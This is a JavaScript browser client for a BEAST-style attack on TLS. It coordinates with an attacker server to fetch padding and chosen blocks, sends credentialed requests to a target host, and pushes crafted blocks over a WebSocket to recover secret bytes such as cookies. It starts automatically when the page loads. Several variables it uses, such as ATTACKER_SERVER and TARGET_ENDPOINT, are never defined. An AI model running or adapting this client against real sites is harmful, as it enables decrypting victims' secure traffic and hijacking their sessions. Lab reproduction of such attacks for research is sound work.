// Polyfill for Promise if not available
if (typeof Promise === 'undefined') {
    window.Promise = function(executor) {
        var self = this;
        this.state = 'pending';
        this.value = null;
        this.onFulfilled = [];
        this.onRejected = [];
        
        function resolve(value) {
            if (self.state === 'pending') {
                self.state = 'fulfilled';
                self.value = value;
                self.onFulfilled.forEach(function(callback) {
                    callback(value);
                });
            }
        }
        
        function reject(reason) {
            if (self.state === 'pending') {
                self.state = 'rejected';
                self.value = reason;
                self.onRejected.forEach(function(callback) {
                    callback(reason);
                });
            }
        }
        
        try {
            executor(resolve, reject);
        } catch (error) {
            reject(error);
        }
    };
    
    Promise.prototype.then = function(onFulfilled, onRejected) {
        var self = this;
        return new Promise(function(resolve, reject) {
            function handleFulfilled(value) {
                try {
                    var result = onFulfilled ? onFulfilled(value) : value;
                    if (result && typeof result.then === 'function') {
                        result.then(resolve, reject);
                    } else {
                        resolve(result);
                    }
                } catch (error) {
                    reject(error);
                }
            }
            
            function handleRejected(reason) {
                try {
                    if (onRejected) {
                        var result = onRejected(reason);
                        if (result && typeof result.then === 'function') {
                            result.then(resolve, reject);
                        } else {
                            resolve(result);
                        }
                    } else {
                        reject(reason);
                    }
                } catch (error) {
                    reject(error);
                }
            }
            
            if (self.state === 'fulfilled') {
                setTimeout(function() { handleFulfilled(self.value); }, 0);
            } else if (self.state === 'rejected') {
                setTimeout(function() { handleRejected(self.value); }, 0);
            } else {
                self.onFulfilled.push(handleFulfilled);
                self.onRejected.push(handleRejected);
            }
        });
    };
    
    Promise.prototype.catch = function(onRejected) {
        return this.then(null, onRejected);
    };
    
    Promise.resolve = function(value) {
        return new Promise(function(resolve) {
            resolve(value);
        });
    };
    
    Promise.reject = function(reason) {
        return new Promise(function(resolve, reject) {
            reject(reason);
        });
    };
}

// Polyfill for fetch if not available
if (typeof fetch === 'undefined') {
    window.fetch = function(url, options) {
        return new Promise(function(resolve, reject) {
            var xhr = new XMLHttpRequest();
            var method = (options && options.method) || 'GET';
            
            xhr.onload = function() {
                resolve({
                    ok: xhr.status >= 200 && xhr.status < 300,
                    status: xhr.status,
                    json: function() {
                        return Promise.resolve(JSON.parse(xhr.responseText || '{}'));
                    },
                    text: function() {
                        return Promise.resolve(xhr.responseText);
                    }
                });
            };
            
            xhr.onerror = function() {
                resolve({
                    ok: false,
                    status: 0
                })
            };

            xhr.ontimeout = function() {
                resolve({
                    ok: false,
                    status: 0
                })
            };

            xhr.withCredentials = true;
            xhr.open(method, url, true);
            xhr.send(options && options.body ? options.body : null);
        });
    };
}

var attackRunning = false;
var wsConnection = null;

var ATTACKER_HOST = '192.168.160.1'
var ATTACKER_PORT = '4444'
var TARGET_HOST = '192.168.160.1';
var TARGET_PORT = '443';

console.log('[SCRIPT LOADED] BEAST attack client initialized', {
    server: ATTACKER_SERVER,
    target: TARGET_HOST + ':' + TARGET_PORT + TARGET_ENDPOINT
});

function updateStatus(text) {
    console.log('[STATUS]', text);
}

// Helper function to construct API URLs
function apiUrl(endpoint) {
    if (ATTACKER_SERVER) {
        return ATTACKER_SERVER + endpoint;
    }
    return endpoint;
}

function startAttack() {
    if (attackRunning) {
        console.log('[TRACE] Attack already running');
        return Promise.resolve();
    }

    console.log('[TRACE] startAttack() called');
    updateStatus('Attack in progress...');
    
    // Notify attacker server to start monitoring
    console.log('[TRACE] Making fetch request to:', apiUrl('/start_attack'));
    try {
        return fetch(apiUrl('/start_attack'), {
            method: 'POST'
        }).then(function(response) {
            console.log('[TRACE] /start_attack response:', response.status);
            if (!response.ok) {
                throw new Error('HTTP ' + response.status);
            }

            console.log('[TRACE] Starting attack loop');
            attackRunning = true;
            requestCount = 0;

            console.log('[TRACE] About to call runAttackLoop()');
            var result = runAttackLoop();
            console.log('[TRACE] runAttackLoop() returned:', result);
            return result;
            
        }).catch(function(error) {
            console.error('[TRACE] startAttack error:', error.message, 'stack:', error.stack);
            console.log('[TRACE] Calling stopAttack()');
            try {
                return stopAttack();
            } catch (e) {
                console.error('[TRACE] stopAttack() threw error:', e.message);
            }
        });
    } catch (e) {
        console.error('[TRACE] startAttack exception (outside promise):', e.message, 'stack:', e.stack);
        return Promise.reject(e);
    }
}

function stopAttack() {
    console.log('[TRACE] stopAttack() called, attackRunning=' + attackRunning);
    var wasRunning = attackRunning;

    attackRunning = false;
    
    // Close WebSocket
    if (wsConnection) {
        console.log('[TRACE] Closing WebSocket');
        try {
            wsConnection.close();
        } catch (e) {
            console.error('[TRACE] WebSocket close error:', e.message);
        }
        wsConnection = null;
    }
    
    // Notify server
    console.log('[TRACE] Sending /stop_attack request');
    return fetch(apiUrl('/stop_attack'), {
        method: 'POST'
    }).catch(function(error) {
        console.error('[TRACE] /stop_attack error:', error.message);
    }).then(function() {
        console.log('[TRACE] stopAttack() completed');
        updateStatus('Attack stopped');
    });
}

function runAttackLoop() {
    console.log('[TRACE] runAttackLoop() called');
    
    function loopCycle() {
        console.log('[TRACE] loopCycle() called');
        if (!attackRunning) {
            console.log('[TRACE] attackRunning=false, ending');
            return Promise.resolve();
        }
        
        console.log('[TRACE] Calling prepareByteGuess()');
        return prepareByteGuess().then(function() {
            console.log('[TRACE] prepareByteGuess() done');
            return;
        }).then(function() {
            console.log('[TRACE] Calling guessLoop()');
            return guessLoop();
        }).then(function(found) {
            console.log('[TRACE] guessLoop() done, found=' + found);
            closeWebSocket();
            
            return loopCycle();
        }).catch(function(error) {
            console.error('[TRACE] loopCycle error:', error.message);
            throw error;
        });
    }
    
    function guessLoop() {
        console.log('[TRACE] guessLoop() called');
        if (!attackRunning) {
            console.log('[TRACE] guessLoop attackRunning=false');
            return Promise.resolve(false);
        }

        console.log('[TRACE] Calling sendNextBlock()');
        return sendNextBlock().then(function(result) {
            console.log('[TRACE] sendNextBlock() done, result:', result);
            var found = Boolean(result.found);
            requestCount++;

            if (!found) {
                console.log('[TRACE] Not found, calling guessLoop again...');
                return guessLoop()
            }
            
            console.log("[FOUND]");
            return found;
        }).catch(function(error) {
            console.error('[TRACE] guessLoop error:', error.message);
            throw error;
        });
    }

    console.log('[TRACE] Starting loopCycle');
    return loopCycle().catch(function(error) {
        console.error('[TRACE] runAttackLoop error:', error.message);
    });
}

function getPadding() {
    console.log('[TRACE] getPadding() called');
    return fetch(apiUrl('/get_pad')).then(function(response) {
        console.log('[TRACE] /get_pad response:', response.status);
        if (!response.ok) {
            throw new Error('Failed to get padding: ' + response.status);
        }
        
        return response.json();
    }).then(function(data) {
        console.log('[TRACE] getPadding() got:', data);
        return data.pad;
    }).catch(function(error) {
        console.error('[TRACE] getPadding error:', error.message);
        return null;
    });
}

function prepareByteGuess() {
    console.log('[TRACE] prepareByteGuess() called');
    return getPadding().then(function(pad) {
        console.log('[TRACE] prepareByteGuess got pad:', pad);
        if (pad === null || pad === undefined) {
            throw new Error('Failed to get padding');
        }

        var targetUrl = 'https://' + TARGET_HOST + ':' + TARGET_PORT + TARGET_ENDPOINT + '?pad=' + encodeURIComponent(pad);
        console.log('[TRACE] Target URL:', targetUrl);

        return fetch(targetUrl, {
            method: 'GET',
            credentials: 'include',
            mode: 'no-cors'
        }).then(function(response) {
            console.log('[TRACE] Target server response:', response.status);
            return response;
        }).catch(function(error) {
            console.error('[TRACE] Target server error:', error.message);
            throw error;
        });
    }).then(function() {
        console.log('[TRACE] reconnectWebSocket()');
        return reconnectWebSocket().then(function(){
            console.log('[TRACE] Sending /confirm_pad');
            return fetch(apiUrl('/confirm_pad'), {
                method: 'POST'
            });
        })
    }).then(function(ack) {
        console.log('[TRACE] /confirm_pad response:', ack.status);
        if (!ack.ok) {
            return safeJson(ack).then(function(data) {
                throw new Error(data.error || 'confirm_pad failed');
            });
        }
    }).catch(function(error) {
        console.error('[TRACE] prepareByteGuess error:', error.message);
        throw error;
    });
}

function sendNextBlock() {
    console.log('[TRACE] sendNextBlock() called');
    return fetch(apiUrl('/get_next')).then(function(response) {
        console.log('[TRACE] /get_next response:', response.status);
        if (!response.ok) {
            return safeJson(response).then(function(data) {
                throw new Error(data.error || 'Failed to get next block');
            });
        }
        
        return response.json();
    }).then(function(data) {
        console.log('[TRACE] Got next block data');
        var nextBase64 = data.next;
        var rawBytes = base64ToBytes(nextBase64);

        if (wsConnection && wsConnection.readyState === WebSocket.OPEN) {
            console.log('[TRACE] Sending WebSocket frame');
            sendWebSocketFrame(wsConnection, rawBytes);
        } else {
            throw new Error('WebSocket not connected');
        }

        console.log('[TRACE] Sending /confirm_next');
        return fetch(apiUrl('/confirm_next'), {
            method: 'POST'
        });
    }).then(function(ack) {
        console.log('[TRACE] /confirm_next response:', ack.status);
        if (!ack.ok) {
            return safeJson(ack).then(function(ackErr) {
                throw new Error(ackErr.error || 'confirm_next failed');
            });
        }

        return ack.json();
    }).catch(function(error) {
        console.error('[TRACE] sendNextBlock error:', error.message);
        throw error;
    });
}

function ensureWebSocket() {
    console.log('[TRACE] ensureWebSocket() called');
    if (wsConnection && wsConnection.readyState === WebSocket.OPEN) {
        console.log('[TRACE] WebSocket already open');
        return Promise.resolve();
    }

    var wsUrl = 'wss://' + TARGET_HOST + ':' + TARGET_PORT + '/beast';
    console.log('[TRACE] Connecting to:', wsUrl);
    
    return connectWebSocket(wsUrl).then(function(ws) {
        console.log('[TRACE] WebSocket connected');
        wsConnection = ws;
    }).catch(function(error) {
        console.error('[TRACE] ensureWebSocket error:', error.message);
        throw error;
    });
}

function reconnectWebSocket() {
    console.log('[TRACE] reconnectWebSocket() called');
    closeWebSocket();
    console.log('[TRACE] Old connection closed, connecting new');
    return ensureWebSocket();
}

function closeWebSocket() {
    console.log('[TRACE] closeWebSocket() called');
    if (wsConnection) {
        try {
            console.log('[TRACE] Closing WebSocket connection');
            wsConnection.close();
        } catch (e) {
            console.warn('[TRACE] Error closing WebSocket:', e.message);
        }
        wsConnection = null;
    }
}

function connectWebSocket(url) {
    return new Promise(function(resolve, reject) {
        try {
            var ws = new WebSocket(url);
            
            ws.onopen = function() {
                console.log('[WEBSOCKET] Connected:', url);
                resolve(ws);
            };
            
            ws.onerror = function(error) {
                console.error('[WEBSOCKET] Error:', error);
                reject(new Error('WebSocket error'));
            };
            
            ws.onclose = function() {
                console.log('[WEBSOCKET] Closed');
            };
            
            ws.onmessage = function(event) {
                console.log('[WEBSOCKET] Message received');
            };
            
            // Timeout after 5 seconds
            setTimeout(function() {
                if (ws.readyState !== WebSocket.OPEN) {
                    reject(new Error('WebSocket connection timeout'));
                }
            }, 5000);
            
        } catch (error) {
            reject(error);
        }
    });
}

function sendWebSocketFrame(ws, rawBytes) {
    try {
        
        var binaryString = '';
        for (var i = 0; i < rawBytes.length; i++) {
            binaryString += String.fromCharCode(rawBytes[i]);
        }
        ws.send(binaryString);
        console.log('[WEBSOCKET] Sent frame buffer:', rawBytes)
        console.log('[WEBSOCKET] Sent frame bytes:', rawBytes.length);
        
    } catch (error) {
        console.error('[WEBSOCKET] Send error:', error);
        throw error;
    }
}

function base64ToBytes(base64) {
    var binString = atob(base64);
    var bytes = new Uint8Array(binString.length);
    
    for (var i = 0; i < binString.length; i++) {
        bytes[i] = binString.charCodeAt(i);
    }
    
    return bytes;
}

function safeJson(response) {
    return response.json().catch(function() {
        return {};
    });
}

// Auto-start attack when script loads
console.log('[TRACE] Setting up auto-start timer...')
setTimeout(function() {
    console.log('[TRACE] Auto-start triggered!')
    try {
        startAttack().catch(function(error) {
            console.error('[TRACE] Auto-start catch error:', error.message, error.stack);
        });
    } catch (error) {
        console.error('[TRACE] Auto-start exception:', error.message, error.stack);
    }
}, 100);